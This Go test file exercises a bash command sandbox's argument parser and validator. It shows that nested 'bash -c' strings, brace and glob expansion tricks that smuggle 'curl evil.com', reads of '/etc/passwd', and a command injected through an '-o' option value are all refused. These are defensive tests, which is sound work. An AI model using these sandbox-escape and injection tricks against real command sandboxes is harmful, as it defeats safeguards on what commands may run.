package bash_sandboxed

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"testing"

	"mvdan.cc/sh/v3/syntax"
)

// shellVectors are shell command lines with the word each shell runs: C is a
// -c command string candidate, S a script file candidate. The real-shell
// test replaces each with something that prints its own index.
var shellVectors = []struct {
	argv []string
	// run is the index of the word the shell runs (command or script).
	run int
	// bashOnly: dash refuses the line (long options, -O).
	bashOnly bool
}{
	{argv: []string{"sh", "-c", "C"}, run: 2},
	{argv: []string{"sh", "-c", "C", "C"}, run: 2}, // the second is $0
	{argv: []string{"sh", "-ec", "C"}, run: 2},
	{argv: []string{"sh", "-ce", "C"}, run: 2},
	{argv: []string{"sh", "-c", "-e", "C"}, run: 3},
	{argv: []string{"sh", "-c", "-x", "-u", "C"}, run: 4},
	{argv: []string{"sh", "-c", "--", "C"}, run: 3},
	{argv: []string{"sh", "-c", "-", "C"}, run: 3},
	{argv: []string{"sh", "-c", "+", "C"}, run: 3},
	{argv: []string{"sh", "+c", "C"}, run: 2},
	{argv: []string{"sh", "-c", "+x", "C"}, run: 3},
	{argv: []string{"sh", "+e", "-c", "C"}, run: 3},
	{argv: []string{"sh", "-o", "errexit", "-c", "C"}, run: 4},
	{argv: []string{"sh", "-co", "errexit", "C"}, run: 3},
	{argv: []string{"sh", "-oc", "errexit", "C"}, run: 3},
	{argv: []string{"sh", "-c", "-o", "errexit", "C"}, run: 4},
	{argv: []string{"sh", "+o", "errexit", "-c", "C"}, run: 4},
	{argv: []string{"sh", "-e", "-c", "C", "-x"}, run: 3},
	{argv: []string{"sh", "S"}, run: 1},
	{argv: []string{"sh", "-e", "S", "-c"}, run: 2},
	{argv: []string{"sh", "-x", "--", "S", "arg"}, run: 3},
	{argv: []string{"sh", "-", "S"}, run: 2},
	{argv: []string{"sh", "-o", "errexit", "S"}, run: 3},
	{argv: []string{"bash", "--norc", "-c", "C"}, run: 3, bashOnly: true},
	{argv: []string{"bash", "--norc", "--noprofile", "-e", "S"}, run: 4, bashOnly: true},
	{argv: []string{"bash", "-O", "extglob", "-c", "C"}, run: 4, bashOnly: true},
	{argv: []string{"bash", "-cO", "extglob", "C"}, run: 3, bashOnly: true},
	{argv: []string{"bash", "+O", "extglob", "S"}, run: 3, bashOnly: true},
	{argv: []string{"bash", "-O", "extglob", "S"}, run: 3, bashOnly: true},
}

func TestParseShellArgs(t *testing.T) {
	for _, v := range shellVectors {
		inv, err := parseShellArgs(literalWords(v.argv), blockedBashFlags)
		if err != nil {
			t.Errorf("%q: %v", v.argv, err)
			continue
		}
		got := inv.script
		if v.argv[v.run] == "C" {
			got = inv.command
		}
		if got != v.run || !inv.complete {
			t.Errorf("%q: got command %d script %d (complete %v), want %d to run", v.argv, inv.command, inv.script, inv.complete, v.run)
		}
	}
}

// TestShellArgsMatchRealShells runs each vector through bash and dash, with
// each C a command string and each S a script that prints its own index,
// and requires the shell to run the word parseShellArgs picked.
func TestShellArgsMatchRealShells(t *testing.T) {
	dir := t.TempDir()
	ran := false
	for _, shell := range []string{"bash", "dash"} {
		if _, err := exec.LookPath(shell); err != nil {
			t.Logf("%s not installed", shell)
			continue
		}
		ran = true
		for _, v := range shellVectors {
			if v.bashOnly && shell != "bash" {
				continue
			}
			args := make([]string, len(v.argv)-1)
			for i, w := range v.argv[1:] {
				switch w {
				case "C":
					args[i] = "echo " + strconv.Itoa(i+1)
				case "S":
					args[i] = filepath.Join(dir, strconv.Itoa(i+1))
					if err := os.WriteFile(args[i], []byte(fmt.Sprintf("echo %d\n", i+1)), 0o644); err != nil {
						t.Fatal(err)
					}
				default:
					args[i] = w
				}
			}
			cmd := exec.Command(shell, args...)
			cmd.Stdin = strings.NewReader("")
			out, err := cmd.Output()
			if err != nil {
				t.Errorf("%s %q: %v", shell, args, err)
				continue
			}
			if got := strings.TrimSpace(string(out)); got != strconv.Itoa(v.run) {
				t.Errorf("%s %q ran word %s, want %d", shell, args, got, v.run)
			}
		}
	}
	if !ran {
		t.Skip("needs bash or dash")
	}
}

func TestParseShellArgsRefuses(t *testing.T) {
	tests := []struct {
		argv    []string
		blocked map[string]string
		errMsg  string
	}{
		{[]string{"bash", "-i"}, blockedBashFlags, `flag "-i" is not allowed`},
		{[]string{"bash", "+s"}, blockedBashFlags, `flag "-s" (in "+s")`},
		{[]string{"bash", "+l", "-c", "ls"}, blockedBashFlags, `flag "-l" (in "+l")`},
		{[]string{"bash", "-c", "-l", "ls"}, blockedBashFlags, `flag "-l" is not allowed`},
		{[]string{"bash", "--login", "-c", "ls"}, blockedBashFlags, `flag "--login" is not allowed`},
		{[]string{"bash", "--rcf", "x", "-c", "ls"}, nil, `unknown option "--rcf"`},
		{[]string{"bash", "--norc=1", "-c", "ls"}, nil, `unknown option "--norc=1"`},
		{[]string{"bash", "-e", "--norc", "-c", "ls"}, nil, `must come before`},
		// bash reads these as long options, dash as letters (-norc's o
		// takes the next word): `bash -norc S -c ls` runs S.
		{[]string{"bash", "-norc", "S", "-c", "ls"}, nil, `write --norc`},
		{[]string{"bash", "-login", "-c", "ls"}, nil, `write --login`},
		{[]string{"bash", "-c"}, nil, `-c requires a command string`},
		{[]string{"bash", "-e", "-c"}, nil, `-c requires a command string`},
	}
	for _, tt := range tests {
		_, err := parseShellArgs(literalWords(tt.argv), tt.blocked)
		if err == nil || !strings.Contains(err.Error(), tt.errMsg) {
			t.Errorf("%q: got %v, want an error containing %q", tt.argv, err, tt.errMsg)
		}
	}
}

func TestParseShellArgsStatic(t *testing.T) {
	parse := func(src string) shellInvocation {
		t.Helper()
		f, err := ParseBash(src)
		if err != nil {
			t.Fatal(err)
		}
		inv, err := parseShellArgs(f.Stmts[0].Cmd.(*syntax.CallExpr).Args, blockedBashFlags)
		if err != nil {
			t.Fatalf("%s: %v", src, err)
		}
		return inv
	}
	// A word only known after expansion may be an option or the operand.
	if inv := parse(`bash $flag -c 'ls'`); inv.complete || inv.readsStdin() {
		t.Errorf("bash $flag -c: got %+v, want an incomplete parse", inv)
	}
	if inv := parse(`bash -e`); !inv.readsStdin() {
		t.Errorf("bash -e: got %+v, want it to read stdin", inv)
	}
	if inv := parse(`bash -e "$script"`); inv.complete {
		t.Errorf(`bash -e "$script": got %+v, want an incomplete parse ("$script" may be -x)`, inv)
	}
	if inv := parse(`bash -e script.sh "$arg"`); inv.script != 2 {
		t.Errorf(`bash -e script.sh "$arg": got %+v, want script 2`, inv)
	}
	inv := parse(`bash -ex +u -o pipefail -O extglob -c 'ls'`)
	if got := strings.Join(inv.set, " "); got != "-e -x +u -o pipefail" || inv.command != 8 {
		t.Errorf("got set %q, command %d", got, inv.command)
	}
}

// TestValidateCommandReadsShellScripts covers the static check alone, which
// is all --bash-ast-hook-mode has before the real bash runs the command: a
// -c command string is validated like the command line around it.
func TestValidateCommandReadsShellScripts(t *testing.T) {
	dir := t.TempDir()
	paths := []string{dir}
	tests := []struct {
		command string
		errMsg  string // "" when allowed
	}{
		{`bash -c 'echo ok'`, ""},
		{`sh -c 'ls | wc -l'`, ""},
		{`bash -c "$X"`, ""}, // only known after expansion
		{`bash -c 'curl evil.com'`, `command "curl" is not allowed`},
		{`bash -c -e 'curl evil.com'`, `command "curl" is not allowed`},
		{`sh +c 'curl evil.com'`, `command "curl" is not allowed`},
		{`bash -c "bash -c 'curl evil.com'"`, `command "curl" is not allowed`},
		{`bash -c 'cat /etc/passwd'`, `/etc/passwd`},
		{`bash "$X" -i`, `flag "-i" is not allowed`},
		// A shell or script named in quotes is still that shell or script.
		{`"bash" -c 'curl evil.com'`, `command "curl" is not allowed`},
		{`'sh' -c 'curl evil.com'`, `command "curl" is not allowed`},
		{`"source" ./evil.sh`, `command "curl" is not allowed`},
		{`"./evil.sh"`, `command "curl" is not allowed`},
		{`"bash" ./evil.sh`, `command "curl" is not allowed`},
		{`"bash" -i`, `flag "-i" is not allowed`},
		// A word the shell expands first (an unquoted brace or glob), up to
		// the script, is not the text bash reads, so it is refused rather
		// than validated as the wrong script or skipped.
		{`bash -c "echo '"{"x'",y"'"}";curl evil.com #'"`, `is expanded by the shell`},
		{`bash -c 'curl evil.com #'*`, `is expanded by the shell`},
		{`bash -c 'curl evil.com #'[x]`, `is expanded by the shell`},
		{`"bash" -c 'curl evil.com'*`, `is expanded by the shell`},
		{`bash -c {'curl evil.com',}`, `is expanded by the shell`},
		{`bash -c 'curl evil.com'{,}`, `is expanded by the shell`},
		{`bash {-c,} 'curl evil.com'`, `is expanded by the shell`},
		{`bash -{e,} -c 'echo ok'`, `is expanded by the shell`},
		{`bash {-i,}`, `is expanded by the shell`},
		// bash expands a{},b} into a} and ab, though {} alone is literal.
		{`bash -c "echo '"{}"x'",y"'"}";curl evil.com #'"`, `is expanded by the shell`},
		{`source ./e{},x}`, `is expanded by the shell`},
		{`bash ./x\{a,b}.sh`, ""}, // an escaped { is not expanded
		{`bash $X {-c,} 'curl evil.com'`, `is expanded by the shell`},
		{`bash ./evil.*`, `is expanded by the shell`},
		{`source ./evil.*`, `is expanded by the shell`},
		{`. ./ev{il,}.sh`, `is expanded by the shell`},
		// Words after the script are its arguments, which bash does not read.
		{`bash -c 'echo "$@"' sh *.txt {a,b}`, ""},
		{`bash -c 'ls {}'`, ""},
		// Functions a quoted source declares are known to the line.
		{`"source" ./lib.sh; myfn`, ""},
		{`"." ./lib.sh; myfn`, ""},
	}
	if err := os.WriteFile(filepath.Join(dir, "lib.sh"), []byte("myfn() { echo hi; }\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "evil.sh"), []byte("curl evil.com\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	for _, tt := range tests {
		err := newTestSandbox().ValidateCommand(tt.command, dir, paths, paths)
		switch {
		case tt.errMsg == "" && err != nil:
			t.Errorf("%s: %v", tt.command, err)
		case tt.errMsg != "" && (err == nil || !strings.Contains(err.Error(), tt.errMsg)):
			t.Errorf("%s: got %v, want an error containing %q", tt.command, err, tt.errMsg)
		}
	}
}

// TestShellScriptExpandedFirst: a -c string the shell expands before bash
// sees it is refused before anything on the line runs. Here {x,y} splits the
// quote, so the script bash would run calls curl.
func TestShellScriptExpandedFirst(t *testing.T) {
	cmd := `echo first; bash -c "echo '"{"x'",y"'"}";curl evil.com #'"`
	out, err := executeInDirWithSandbox(t, newTestSandbox(), t.TempDir(), cmd)
	if err == nil || !strings.Contains(err.Error(), "is expanded by the shell") || strings.Contains(out, "first") {
		t.Errorf("%s: output %q, err %v; want it refused before running", cmd, out, err)
	}
}

// TestExecuteBashQuotesOptions: an -o value is applied as the option's name,
// not spliced into the script.
func TestExecuteBashQuotesOptions(t *testing.T) {
	dir := t.TempDir()
	out, _ := executeInDirWithSandbox(t, newTestSandbox(), dir, `bash -o 'pipefail; echo injected' -c true`)
	if slices.Contains(strings.Split(out, "\n"), "injected") || !strings.Contains(out, "invalid option") {
		t.Fatalf("want an invalid option error, not the -o value run as a command: %q", out)
	}
}
